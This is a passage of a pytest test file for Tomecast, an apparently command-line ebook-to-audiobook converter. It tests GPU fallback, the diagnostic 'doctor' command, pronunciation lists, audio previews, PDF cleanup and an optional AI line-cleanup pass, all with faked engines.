    monkeypatch.setattr(cli, "vulkan_possible", lambda: True)

    assert cli.main(["convert", str(_epub(tmp_path)), "--no-gpu"]) == 0

    assert [engine.use_gpu for engine in FakeKokoro.made] == [False]
    assert "Using the CPU (turned off with --no-gpu)." in capsys.readouterr().out


def test_gpu_without_a_vulkan_driver_says_so_and_uses_the_cpu(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    assert cli.main(["convert", str(_epub(tmp_path)), "--gpu"]) == 0

    assert [engine.use_gpu for engine in FakeKokoro.made] == [False]
    out = capsys.readouterr().out
    assert "No usable Vulkan graphics driver was found" in out
    assert "vulkan-icd-loader" in out


def test_a_card_that_didnt_work_is_reported(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.setattr(cli, "vulkan_possible", lambda: True)
    FakeKokoro.gpu_warning = "The graphics card didn't work, so Tomecast used the CPU."

    assert cli.main(["convert", str(_epub(tmp_path))]) == 0

    out = capsys.readouterr().out
    assert "Using the CPU." in out
    assert "Note: The graphics card didn't work, so Tomecast used the CPU." in out


def test_the_work_folder_depends_on_the_engine_build(tmp_path: Path) -> None:
    book = _epub(tmp_path)
    root = tmp_path / "data"
    assert work_folder(root, book, "af_heart", 1.0, use_gpu=True) != work_folder(
        root, book, "af_heart", 1.0, use_gpu=False
    )


def test_a_book_resumed_on_another_build_of_the_same_engine_gets_its_own_work_folder(
    tmp_path: Path,
) -> None:
    """-tc1 and -tc2 of audio.cpp 0.9.8 differ in eSpeak's language tags (#132): a book begun
    on one never takes up the other's pieces, since the build's SHA-256 is in the key."""
    book = _epub(tmp_path)
    root = tmp_path / "data"
    slot = audiocpp.engine_asset(False).slot
    folders = []
    for build, sha256 in (("tc1", "1" * 64), ("tc2", "2" * 64)):
        (root / build).mkdir(parents=True)
        (root / build / ".tomecast-sha256").write_text(sha256)
        folders.append(work_folder(root, book, "af_heart", 1.0, builds={slot: root / build}))
    assert folders[0] != folders[1]


def test_doctor_prints_what_a_bug_report_needs(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.setattr(cli, "vulkan_possible", lambda: True)

    assert cli.main(["doctor"]) == 0

    out = capsys.readouterr().out
    for expected in (
        f"Tomecast {__version__}",
        "Distro: ",
        "glibc: ",
        "CPU threads: ",
        "Vulkan possible: yes",
        "Vulkan devices: not checked (the graphics-card engine isn't installed yet)",
        f"audio.cpp {audiocpp.AUDIOCPP_VERSION} voice engine (CPU): no",
        "Kokoro voice model (82M, 8-bit): no",
    ):
        assert expected in out


def test_doctor_says_a_damaged_model_is_damaged_not_missing(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """A model that's there but fails its checksum (cut short, or a byte changed) isn't shown
    as "no": the doctor says it's damaged and will be downloaded again."""
    root = tmp_path / "data"
    kokoro = root / manifest.KOKORO_Q8.path
    kokoro.parent.mkdir(parents=True)
    kokoro.write_bytes(b"GGUF" + bytes(1000))  # cut short
    layout = manifest.LAYOUT_ADDON.assets[0]
    (root / layout.path).parent.mkdir(parents=True, exist_ok=True)
    (root / layout.path).write_bytes(b"not the model")

    assert cli.main(["doctor"]) == 0

    out = capsys.readouterr().out
    assert (
        "  Kokoro voice model (82M, 8-bit): damaged (the size or checksum is wrong), will be "
        "downloaded again when it's next needed" in out
    )
    assert f"{manifest.ESPEAK_NG.name}: no" in out  # missing stays "no"
    assert (
        f"{manifest.LAYOUT_ADDON.switch}, {manifest.LAYOUT_ADDON.name}: damaged ({layout.name}: "
        "the size or checksum is wrong)" in out
    )
    assert kokoro.read_bytes() == b"GGUF" + bytes(1000)  # the doctor changes nothing


def test_doctor_lists_devices_when_the_vulkan_engine_is_installed(
    monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.setattr(
        cli,
        "file_state",
        lambda asset, root: "installed" if "graphics" in asset.name else "missing",
    )
    monkeypatch.setattr(
        cli,
        "build_in_use",
        lambda asset, root: root / "engines" / "vulkan" if "graphics" in asset.name else None,
    )
    monkeypatch.setattr(
        cli,
        "list_devices",
        lambda executable, **_: [
            GpuDevice(0, "Vulkan0", "NVIDIA RTX PRO 1000", "gpu", 7 * 2**30, 8 * 2**30)
        ],
    )

    assert cli.main(["doctor"]) == 0

    out = capsys.readouterr().out
    assert "0: NVIDIA RTX PRO 1000 (gpu, 7.0 of 8.0 GiB free)" in out
    assert "(graphics card): yes" in out


def test_doctor_says_why_it_waits_when_the_card_is_slow_to_answer(
    monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.setattr(
        cli,
        "build_in_use",
        lambda asset, root: root / "engines" / "vulkan" if "graphics" in asset.name else None,
    )

    def slow_listing(executable: Path, *, slow: Callable[[], None] | None = None) -> None:
        assert slow is not None  # the doctor asks to be told
        slow()  # a busy machine: the driver keeps it waiting
        return None  # and in the end it didn't answer

    monkeypatch.setattr(cli, "list_devices", slow_listing)

    assert cli.main(["doctor"]) == 0

    out = capsys.readouterr().out
    waiting = out.index("Waiting for the graphics card to answer")
    assert waiting < out.index("Vulkan devices: couldn't tell")


# --- text prep and pronunciation lists --------------------------------------------------------


def _story_with_names(tmp_path: Path) -> Path:
    paragraph = "Then Zorp met Quillon. Zorp paid $5 to Dr. Smith. " * 2
    return build_epub(
        tmp_path / "names.epub",
        [Page("one.xhtml", f"<h1>Chapter 1</h1><p>{paragraph}</p><p>Then Zorp left Quillon.</p>")],
        toc=[NavPoint("Chapter 1", "one.xhtml")],
        title="Names",
    )


def test_convert_says_numbers_and_abbreviations_right(tmp_path: Path) -> None:
    assert cli.main(["convert", str(_story_with_names(tmp_path))]) == 0
    spoken = " ".join(FakeKokoro.texts)
    assert "Chapter one" in spoken
    assert "paid five dollars to Doctor Smith" in spoken
    assert "$" not in spoken


def test_convert_uses_the_global_and_the_books_pronunciation_lists(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    book = _story_with_names(tmp_path)
    (tmp_path / "data").mkdir()
    (tmp_path / "data" / "pronunciations.txt").write_text(
        "Zorp → zorp-ee\nQuillon → kwill-ON\n", encoding="utf-8"
    )
    (tmp_path / "names.pronunciations.txt").write_text("Zorp → zawp\n", encoding="utf-8")

    assert cli.main(["convert", str(book)]) == 0

    spoken = " ".join(FakeKokoro.texts)
    assert "Then Zawp met Kwill-on." in spoken  # the book's list wins; ON was lowercased
    assert "Zorp" not in spoken
    assert "Using 3 pronunciation fixes." in capsys.readouterr().out


def test_convert_warns_about_bad_lines_in_a_list_and_carries_on(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    book = _story_with_names(tmp_path)
    (tmp_path / "names.pronunciations.txt").write_text(
        "Zorp → /zɔːp/\nthis line has no arrow\nQuillon → kwill-on\n", encoding="utf-8"
    )

    assert cli.main(["convert", str(book)]) == 0

    err = capsys.readouterr().err
    assert "names.pronunciations.txt, line 1" in err
    assert "names.pronunciations.txt, line 2" in err
    assert "Kwill-on" in " ".join(FakeKokoro.texts)


def test_names_lists_the_unusual_words_with_counts(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    assert cli.main(["names", str(_story_with_names(tmp_path))]) == 0
    lines = capsys.readouterr().out.splitlines()
    assert lines[0].split() == ["Zorp", "5"]
    assert lines[1].split() == ["Quillon", "3"]
    assert any("tomecast preview" in line and "names.pronunciations.txt" in line for line in lines)


def test_names_skips_words_that_already_have_a_fix_and_honours_min_count(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    book = _story_with_names(tmp_path)
    (tmp_path / "names.pronunciations.txt").write_text("zorp → zawp\n", encoding="utf-8")
    assert cli.main(["names", str(book)]) == 0
    assert capsys.readouterr().out.splitlines()[0].split() == ["Quillon", "3"]

    assert cli.main(["names", str(book), "--min-count", "50"]) == 0
    assert capsys.readouterr().out == "No unusual names found.\n"


def test_names_limit_shows_the_most_frequent(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    assert cli.main(["names", str(_story_with_names(tmp_path)), "--limit", "1"]) == 0
    out = capsys.readouterr().out
    assert "Zorp" in out
    assert "Quillon" not in out.split("…and")[0]
    assert "…and 1 more" in out


def test_names_explains_bad_input(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    assert cli.main(["names", str(tmp_path / "missing.epub")]) == 1
    assert "doesn't exist" in capsys.readouterr().err
    odt = tmp_path / "book.odt"  # a format Tomecast doesn't read
    odt.write_bytes(b"PK\x03\x04 not really")
    assert cli.main(["names", str(odt)]) == 1
    assert "can't read .odt files" in capsys.readouterr().err


_DRM = b"""<?xml version="1.0"?>
<encryption xmlns="urn:oasis:names:tc:opendocument:xmlns:container"
            xmlns:enc="http://www.w3.org/2001/04/xmlenc#">
  <enc:EncryptedData>
    <enc:EncryptionMethod Algorithm="http://www.w3.org/2001/04/xmlenc#aes128-cbc"/>
    <enc:CipherData><enc:CipherReference URI="OEBPS/one.xhtml"/></enc:CipherData>
  </enc:EncryptedData>
</encryption>"""


def _locked_epub(path: Path) -> Path:
    return build_epub(
        path, [Page("one.xhtml", "<p>Text.</p>")], extra_files={"META-INF/encryption.xml": _DRM}
    )


def _epub_missing_a_file(path: Path) -> Path:
    pages = [Page("one.xhtml", "<p>One.</p>"), Page("two.xhtml", "<p>Two.</p>")]
    return without_file(build_epub(path, pages), "OEBPS/two.xhtml")


@pytest.mark.parametrize("command", ["convert", "names"])
@pytest.mark.parametrize(
    ("make", "name", "message"),
    [
        (
            _locked_epub,
            "locked.epub",
            "couldn't read locked.epub: it's DRM-protected, and Tomecast can only read DRM-free "
            "books",
        ),
        (
            _epub_missing_a_file,
            "missing-file.epub",
            "couldn't read missing-file.epub: it's damaged: OEBPS/two.xhtml is missing",
        ),
    ],
)
def test_a_book_that_cant_be_read_inside_is_named_in_the_error(
    tmp_path: Path,
    capsys: pytest.CaptureFixture[str],
    command: str,
    make: Callable[[Path], Path],
    name: str,
    message: str,
) -> None:
    """The EPUB reader's messages about the book's insides don't name the file ("it's
    DRM-protected, …"), so the command line names it, as the window does."""
    book = make(tmp_path / name)

    assert cli.main([command, str(book)]) == 1
    assert capsys.readouterr().err == f"tomecast: error: {message}\n"


# --- preview ----------------------------------------------------------------------------------


@pytest.fixture
def played(monkeypatch: pytest.MonkeyPatch) -> list[Path]:
    """Pretend there is an audio player, and record which WAV files it was asked to play."""
    heard: list[Path] = []

    def fake_play(wav: Path) -> None:
        assert wav.stat().st_size > 0
        heard.append(wav)

    monkeypatch.setattr(cli, "find_player", lambda: "/usr/bin/fake-player")
    monkeypatch.setattr(cli, "play", fake_play)
    return heard


def test_preview_voices_the_text_and_plays_it(
    played: list[Path], capsys: pytest.CaptureFixture[str]
) -> None:
    assert cli.main(["preview", "Galadriel"]) == 0
    assert FakeKokoro.texts == ["Galadriel"]
    assert len(played) == 1
    assert "Saying" not in capsys.readouterr().out  # nothing changed, so nothing to announce


def test_preview_takes_several_words_without_quotes(played: list[Path]) -> None:
    assert cli.main(["preview", "Hello", "there", "Galadriel"]) == 0
    assert FakeKokoro.texts == ["Hello there Galadriel"]


def test_preview_applies_the_lists_and_the_number_rules(
    tmp_path: Path, played: list[Path], capsys: pytest.CaptureFixture[str]
) -> None:
    (tmp_path / "data").mkdir()
    (tmp_path / "data" / "pronunciations.txt").write_text("Galadriel → ga-LAD-ree-el\n")
    assert cli.main(["preview", "Galadriel paid $5."]) == 0
    assert FakeKokoro.texts == ["Ga-lad-ree-el paid five dollars."]
    assert "Saying: Ga-lad-ree-el paid five dollars." in capsys.readouterr().out


def test_preview_can_use_a_books_list(tmp_path: Path, played: list[Path]) -> None:
    book = _epub(tmp_path)
    (tmp_path / "story.pronunciations.txt").write_text("Zorp → zawp\n")
    assert cli.main(["preview", "Zorp", "--book", str(book)]) == 0
    assert FakeKokoro.texts == ["Zawp"]
    assert cli.main(["preview", "Zorp"]) == 0
    assert FakeKokoro.texts[-1] == "Zorp"


def test_preview_raw_says_exactly_what_was_typed(tmp_path: Path, played: list[Path]) -> None:
    (tmp_path / "data").mkdir()
    (tmp_path / "data" / "pronunciations.txt").write_text("Galadriel → ga-lad-ree-el\n")
    assert cli.main(["preview", "--raw", "Galadriel $5"]) == 0
    assert FakeKokoro.texts == ["Galadriel $5"]


def test_preview_writes_a_wav_file_instead_of_playing(
    tmp_path: Path, played: list[Path], capsys: pytest.CaptureFixture[str]
) -> None:
    out = tmp_path / "word.wav"
    assert cli.main(["preview", "Galadriel", "-o", str(out)]) == 0
    assert played == []
    with wave.open(str(out)) as wav:
        assert wav.getframerate() == 24000
        assert wav.getnframes() > 0
    assert f"Saved {out}" in capsys.readouterr().out


def test_preview_will_not_overwrite_without_force(
    tmp_path: Path, played: list[Path], capsys: pytest.CaptureFixture[str]
) -> None:
    out = tmp_path / "word.wav"
    out.write_bytes(b"keep me")
    assert cli.main(["preview", "Galadriel", "-o", str(out)]) == 1
    assert "already exists" in capsys.readouterr().err
    assert out.read_bytes() == b"keep me"
    assert cli.main(["preview", "Galadriel", "-o", str(out), "--force"]) == 0
    assert out.read_bytes() != b"keep me"


def test_preview_with_a_long_text_voices_it_in_pieces_and_joins_them(
    tmp_path: Path, played: list[Path]
) -> None:
    sentence = "The boats drifted slowly toward the far green shore. "
    out = tmp_path / "long.wav"
    assert cli.main(["preview", sentence * 8, "-o", str(out)]) == 0
    assert len(FakeKokoro.texts) > 1
    assert all(len(text) <= 200 for text in FakeKokoro.texts)
    assert " ".join(FakeKokoro.texts) == (sentence * 8).strip()


def test_preview_passes_the_voice_and_speed_to_the_engine(
    played: list[Path], monkeypatch: pytest.MonkeyPatch
) -> None:
    seen: dict[str, object] = {}

    class Recording(FakeKokoro):
        def __init__(
            self, root: Path, *, voice: str, speed: float, use_gpu: bool = False, **kwargs: object
        ) -> None:
            super().__init__(root, voice=voice, speed=speed, use_gpu=use_gpu, **kwargs)
            seen.update(voice=voice, speed=speed)

    monkeypatch.setattr(cli, "AutoKokoro", Recording)
    assert cli.main(["preview", "Hi", "--voice", "bm_george", "--speed", "1.25"]) == 0
    assert seen == {"voice": "bm_george", "speed": 1.25}


def test_preview_is_time_stretched_above_the_voices_own_top_speed_like_the_book(
    tmp_path: Path, played: list[Path]
) -> None:
    text = "Galadriel went down to the river"
    seconds: dict[str, float] = {}
    for speed in ("1.0", "1.5", "2.0", "3.0"):
        out = tmp_path / f"{speed}.wav"
        assert cli.main(["preview", text, "--speed", speed, "-o", str(out)]) == 0
        seconds[speed] = wav_info(out).seconds

    # The voice speaks at most 1.5x; the rest is the time-stretch the book gets when packaged.
    for speed in ("1.5", "2.0", "3.0"):
        assert seconds[speed] == pytest.approx(seconds["1.0"] / float(speed), rel=0.05)
    assert FakeKokoro.texts == [text] * 4  # every word, every time


def test_preview_uses_the_graphics_card_when_there_is_one(
    played: list[Path], monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(cli, "vulkan_possible", lambda: True)
    assert cli.main(["preview", "Hi"]) == 0
    assert FakeKokoro.made[-1].use_gpu is True
    assert cli.main(["preview", "Hi", "--no-gpu"]) == 0
    assert FakeKokoro.made[-1].use_gpu is False


def test_preview_says_when_it_fell_back_to_the_cpu(
    played: list[Path], monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.setattr(cli, "vulkan_possible", lambda: True)
    FakeKokoro.gpu_warning = "The graphics card didn't start, so the CPU is used."
    assert cli.main(["preview", "Hi"]) == 0
    assert "the CPU is used" in capsys.readouterr().err


def test_preview_says_when_the_card_ran_out_of_memory_partway(
    played: list[Path], monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.setattr(cli, "vulkan_possible", lambda: True)
    FakeKokoro.oom_at = 1
    assert cli.main(["preview", "Hi"]) == 0
    assert capsys.readouterr().err.count(f"Note: {audiocpp.RAN_OUT_OF_MEMORY_NOTE}") == 1


def test_preview_needs_something_to_say(
    played: list[Path], capsys: pytest.CaptureFixture[str]
) -> None:
    assert cli.main(["preview", "...", "***"]) == 1
    assert "nothing to say" in capsys.readouterr().err
    assert FakeKokoro.texts == []


def test_preview_without_an_audio_player_suggests_a_file(
    monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.setattr(cli, "find_player", lambda: None)
    assert cli.main(["preview", "Hi"]) == 1
    assert "-o FILE.wav" in capsys.readouterr().err
    assert FakeKokoro.texts == []


def test_preview_reports_a_player_that_fails(
    monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    def fail(wav: Path) -> None:
        raise RuntimeError("pw-play failed: no sound server")

    monkeypatch.setattr(cli, "find_player", lambda: "/usr/bin/fake-player")
    monkeypatch.setattr(cli, "play", fail)
    assert cli.main(["preview", "Hi"]) == 1
    assert "no sound server" in capsys.readouterr().err


def test_preview_reports_engine_failures(
    played: list[Path], capsys: pytest.CaptureFixture[str]
) -> None:
    FakeKokoro.fail_with = "the voice engine failed (HTTP 500): out of memory"
    assert cli.main(["preview", "Hi"]) == 1
    assert "out of memory" in capsys.readouterr().err


def test_preview_and_names_are_listed_in_the_help(capsys: pytest.CaptureFixture[str]) -> None:
    assert cli.main([]) == 0
    out = capsys.readouterr().out
    assert "preview" in out
    assert "names" in out


# --- PDF books and cleanup ---------------------------------------------------------------------


def _pdf(tmp_path: Path) -> Path:
    """Contents, then two short chapters over three pages with a running header, page
    numbers and a footnote."""
    contents = PageBuilder()
    contents.heading("Contents", size=16)
    contents.line("Chapter One ........ 1")
    contents.line("Chapter Two ........ 2")
    contents.line("Afterword ........ 3")
    one = PageBuilder().header("A STORY").footer("1")
    one.heading("Chapter One", size=16)
    one.paragraph(["It began.^1^ It went on."])
    one.footnotes(["^1^ As stories do."])
    two = PageBuilder().header("A STORY").footer("2")
    two.heading("Chapter Two", size=16)
    two.paragraph(["It ended without a"])
    three = PageBuilder().header("A STORY").footer("3")
    three.paragraph(["period"], indent=0)
    return build_pdf(
        tmp_path / "story.pdf", [contents.page, one.page, two.page, three.page], title="A Story"
    )


def test_convert_reads_a_pdf_and_leaves_out_the_page_furniture(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    assert cli.main(["convert", str(_pdf(tmp_path))]) == 0

    assert (tmp_path / "story.m4b").is_file()
    out = capsys.readouterr().out
    assert "Skipping 1 section: “Contents”." in out
    assert (
        "Left out: page numbers and running headers and footers (6), footnote markers (1), "
        "footnote text (1)."
    ) in out
    assert "Converting “A Story”: 2 chapters" in out
    assert " ".join(FakeKokoro.texts) == (
        "Chapter One It began. It went on. Chapter Two It ended without a period"
    )


def test_convert_says_what_the_reader_left_out_before_it_starts(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """Text the reader couldn't read (here, a line set up the side of a short last page) is
    named with the cleanup notes, before the voice starts, not only when the audiobook is
    done."""
    first = PageBuilder()
    first.paragraph(["It began. It went on."])
    second = PageBuilder()
    second.paragraph(["It ended."])
    second.page.lines.append(Line(24, 200, spans("Project Gutenberg EBook #7256", 8), angle=90))
    book = build_pdf(tmp_path / "story.pdf", [first.page, second.page], title="A Story")

    assert cli.main(["convert", str(book)]) == 0

    out = capsys.readouterr().out
    note = "Note: Text set sideways on page 2 is left out: Tomecast can't read sideways text yet."
    assert out.index(note) < out.index("Converting “A Story”")


def test_convert_cleanup_options(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    book = _pdf(tmp_path)
    arguments = ["convert", str(book), "--force", "--keep-front-matter", "--keep-page-numbers"]

    assert cli.main([*arguments, "--footnotes", "end"]) == 0

    out = capsys.readouterr().out
    assert "Skipping" not in out
    assert "Left out: footnote markers (1)." in out
    assert "Converting “A Story”: 3 chapters" in out
    assert " ".join(FakeKokoro.texts) == (
        # Kept page numbers and headers are spoken like any text, numbers as words.
        "Contents Chapter One ........ one Chapter Two ........ two Afterword ........ three "
        "A STORY Chapter One It began. It went on. one A STORY As stories do. Chapter Two "
        "It ended without a two A STORY period three"
    )


def test_convert_says_what_cleanup_left_out_when_it_leaves_nothing_to_read(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """A book whose text cleanup leaves all out isn't a book with no text: the error says
    what was left out."""
    page = PageBuilder()
    for cells in [("Item", "Cost", "Day"), ("Combs", "$1.87", "Monday"),
                  ("Chain", "$21", "Tuesday"), ("Hair", "$20", "Friday")]:  # fmt: skip
        for column, cell in enumerate(cells):
            page.line(cell, y=page.y, x=72 + column * 110)
        page.y -= 14
    book = build_pdf(tmp_path / "prices.pdf", [page.page])

    assert cli.main(["convert", str(book)]) == 1

    err = capsys.readouterr().err
    assert "no readable text" not in err
    assert "nothing is left to read in prices.pdf" in err
    assert "Left out: tables (1)." in err
    assert not (tmp_path / "prices.m4b").exists()


# --- the AI cleanup pass (--ai-cleanup) ----------------------------------------------------

AI_JUNK = ("[Blank Page]", "TRANSCRIBER'S NOTE")


def _story_txt(tmp_path: Path) -> Path:
    path = tmp_path / "story.txt"
    path.write_text(
        "A Story\n\nby Someone\n\n\nCHAPTER I.\n\nIt began. It went on.\n\n"
        f"{AI_JUNK[0]}\n\nIt ended.\n\n{AI_JUNK[1]}\n\nCHAPTER II.\n\nMore of it.\n"
    )
    return path


class _DropAllServer:
    """Stands in for the judge's model in llama-server (LlamaModel): it labels every line
    it's asked about "drop", and keeps the configs it was started with."""

    started = 0
    stopped = 0
    configs: ClassVar[list[Any]] = []

    def __init__(self, config: Any, **kwargs: Any) -> None:  # cancelled=, as LlamaModel takes
        self.config = config
        _DropAllServer.started += 1
        _DropAllServer.configs.append(config)

    def __enter__(self) -> "_DropAllServer":
        return self

    def __exit__(self, *exc: object) -> None:
        _DropAllServer.stopped += 1

    def generate_json(
        self, messages: object, schema: Mapping[str, Any], max_tokens: int, timeout: float
    ) -> Any:
        from tomecast.ai.judge import Reply

        return Reply(json.dumps(dict.fromkeys(schema["properties"], "drop")))


@pytest.fixture
def ai_pass(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> list[Sequence[Asset]]:
    """The AI pass's download step and server, faked: what consent was asked about."""
    from tomecast import downloads
    from tomecast.ai import cleanup_pass

    asked: list[Sequence[Asset]] = []

    def prepare(assets: Sequence[Asset], root: Path, *, consent: Any, **kwargs: object) -> Any:
        asked.append(assets)
        if not consent(assets, False):
            raise downloads.DownloadDeclined("nothing was downloaded")
        return downloads.Prepared(builds={})

    monkeypatch.setattr(downloads, "prepare", prepare)
    monkeypatch.setattr(cleanup_pass, "LlamaModel", _DropAllServer)
    monkeypatch.setattr(cleanup_pass, "voice_threads", lambda: 2)
    monkeypatch.setattr(cleanup_pass, "idle_cpus", lambda: None)
    _DropAllServer.started = _DropAllServer.stopped = 0
    _DropAllServer.configs = []
    FakeKokoro.texts = []
    return asked


def test_convert_with_ai_cleanup_shows_the_licence_and_leaves_out_stray_lines(
    tmp_path: Path, ai_pass: list[Sequence[Asset]], capsys: pytest.CaptureFixture[str]
) -> None:
    from tomecast import manifest

    assert cli.main(["convert", str(_story_txt(tmp_path)), "--ai-cleanup", "--yes"]) == 0
    out = capsys.readouterr().out
    assert ai_pass == [manifest.AI_CLEANUP_ASSETS]
    assert "LFM3-1.7B AI cleanup model" in out and "Total: 1.07 GB" in out
    assert "LFM Open License v1.0" in out and "US$10 million" in out
    assert manifest.LFM3_LICENCE.url in out
    assert "The AI pass left out 2 lines." in out
    assert "Tidying up on the CPU (2 threads)." in out
    assert _DropAllServer.started == _DropAllServer.stopped == 1
    assert _DropAllServer.configs[0].device is None
    spoken_text = " ".join(FakeKokoro.texts)
    assert "Blank Page" not in spoken_text and "TRANSCRIBER" not in spoken_text
    assert "It began. It went on." in spoken_text and "More of it." in spoken_text


def _a_card_to_use(monkeypatch: pytest.MonkeyPatch, tmp_path: Path) -> None:
    """A Vulkan driver, and a discrete card that the voice engine and llama.cpp both see."""
    from tomecast.engines import llamacpp
    from tomecast.hardware import GpuDevice

    card = GpuDevice(0, "Vulkan0", "NVIDIA GeForce RTX 3090", "gpu", 23 * 10**9, 25 * 10**9)
    listed = [llamacpp.LlamaDevice("Vulkan0", "NVIDIA GeForce RTX 3090", 24822, 24000)]
    monkeypatch.setattr(cli, "vulkan_possible", lambda: True)
    monkeypatch.setattr(llamacpp, "build_in_use", lambda asset, root: tmp_path / "audiocpp")
    monkeypatch.setattr(llamacpp, "list_devices", lambda *args, **kwargs: [card])
    monkeypatch.setattr(llamacpp, "llama_devices", lambda *args: listed)


def test_convert_with_ai_cleanup_runs_the_pass_on_the_graphics_card(
    tmp_path: Path,
    ai_pass: list[Sequence[Asset]],
    capsys: pytest.CaptureFixture[str],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from tomecast import manifest

    _a_card_to_use(monkeypatch, tmp_path)
    assert cli.main(["convert", str(_story_txt(tmp_path)), "--ai-cleanup", "--yes"]) == 0
    out = capsys.readouterr().out
    assert ai_pass == [(manifest.LLAMACPP_VULKAN, manifest.LFM3_QAD_Q4_0)]
    assert "llama.cpp 1.1.1 AI engine (graphics card)" in out and "Total: 1.08 GB" in out
    assert "Tidying up on the graphics card: NVIDIA GeForce RTX 3090." in out
    assert "on the CPU" not in out
    [config] = _DropAllServer.configs
    assert (config.device, config.gpu_layers) == ("Vulkan0", 99)
    assert "The AI pass left out 2 lines." in out


def test_convert_with_ai_cleanup_and_no_gpu_runs_the_pass_on_the_cpu(
    tmp_path: Path,
    ai_pass: list[Sequence[Asset]],
    capsys: pytest.CaptureFixture[str],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from tomecast import manifest

    _a_card_to_use(monkeypatch, tmp_path)
    args = ["convert", str(_story_txt(tmp_path)), "--ai-cleanup", "--yes", "--no-gpu"]
    assert cli.main(args) == 0
    out = capsys.readouterr().out
    assert ai_pass == [manifest.AI_CLEANUP_ASSETS]
    assert "Tidying up on the CPU (2 threads)." in out
    assert [config.device for config in _DropAllServer.configs] == [None]


def test_convert_with_ai_cleanup_on_a_busy_computer_says_it_takes_fewer_threads(
    tmp_path: Path,
    ai_pass: list[Sequence[Asset]],
    capsys: pytest.CaptureFixture[str],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from tomecast.ai import cleanup_pass

    monkeypatch.setattr(cleanup_pass, "voice_threads", lambda: 8)
    monkeypatch.setattr(cleanup_pass, "idle_cpus", lambda: 1.5)  # of 16: a busy computer
    assert cli.main(["convert", str(_story_txt(tmp_path)), "--ai-cleanup", "--yes"]) == 0
    assert "Tidying up on the CPU (2 threads)." in capsys.readouterr().out
    assert [config.threads for config in _DropAllServer.configs] == [2]


def test_convert_with_ai_cleanup_says_why_the_card_isnt_used(
    tmp_path: Path,
    ai_pass: list[Sequence[Asset]],
    capsys: pytest.CaptureFixture[str],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from tomecast.engines import llamacpp

    _a_card_to_use(monkeypatch, tmp_path)
    monkeypatch.setattr(llamacpp, "llama_devices", lambda *args: None)  # it can't list them
    assert cli.main(["convert", str(_story_txt(tmp_path)), "--ai-cleanup", "--yes"]) == 0
    captured = capsys.readouterr()
    lines = captured.out.splitlines()
    why = "The graphics cards couldn't be listed, so Tomecast runs the AI pass on the CPU."
    where = lines.index(why)
    assert lines[where + 1] == "Tidying up on the CPU (2 threads)."
    assert why not in captured.err  # said once, before the pass


class _LostCardServer(_DropAllServer):
    """The judge's model on a card that stops working at its first question."""

    def generate_json(
        self, messages: object, schema: Mapping[str, Any], max_tokens: int, timeout: float
    ) -> Any:
        from tomecast.ai.llama import LlamaError

        if self.config.gpu_layers:
            raise LlamaError("llama-server isn't running")
        return super().generate_json(messages, schema, max_tokens, timeout)


def test_convert_with_ai_cleanup_carries_on_on_the_cpu_when_the_card_stops_working(
    tmp_path: Path,
    ai_pass: list[Sequence[Asset]],
    capsys: pytest.CaptureFixture[str],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from tomecast.ai import cleanup_pass

    _a_card_to_use(monkeypatch, tmp_path)
    monkeypatch.setattr(cleanup_pass, "LlamaModel", _LostCardServer)
    assert cli.main(["convert", str(_story_txt(tmp_path)), "--ai-cleanup", "--yes"]) == 0
    captured = capsys.readouterr()
    assert "Tidying up on the graphics card: NVIDIA GeForce RTX 3090." in captured.out
    assert "The AI pass left out 2 lines." in captured.out  # every chapter was judged
    assert (
        "Note: The graphics card stopped working during the AI pass, so Tomecast carried on "
        "with it on the CPU." in captured.err
    )
    assert [config.device for config in _DropAllServer.configs] == ["Vulkan0", None]
    spoken_text = " ".join(FakeKokoro.texts)
    assert "It began. It went on." in spoken_text and "More of it." in spoken_text


def test_convert_with_ai_cleanup_without_yes_and_no_terminal_goes_on_with_the_rules(
    tmp_path: Path, ai_pass: list[Sequence[Asset]], capsys: pytest.CaptureFixture[str]
) -> None:
    assert cli.main(["convert", str(_story_txt(tmp_path)), "--ai-cleanup"]) == 0
    captured = capsys.readouterr()
    assert "run again with --yes to allow the download" in captured.out
    assert "cleaned by the rules alone" in captured.err
    assert _DropAllServer.started == 0
    assert "TRANSCRIBER'S NOTE" in " ".join(FakeKokoro.texts)  # the rules keep it
    assert (tmp_path / "story.m4b").is_file()


def test_convert_with_ai_cleanup_goes_on_with_the_rules_when_the_pass_fails_its_check(
    tmp_path: Path,
    ai_pass: list[Sequence[Asset]],
    capsys: pytest.CaptureFixture[str],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A failed safety check (or any error the pass didn't expect) never stops the book."""
    from tomecast.ai import judge

    def check_chapters(*args: object) -> None:
        raise judge.EditCheckError("kept line 3 changed")

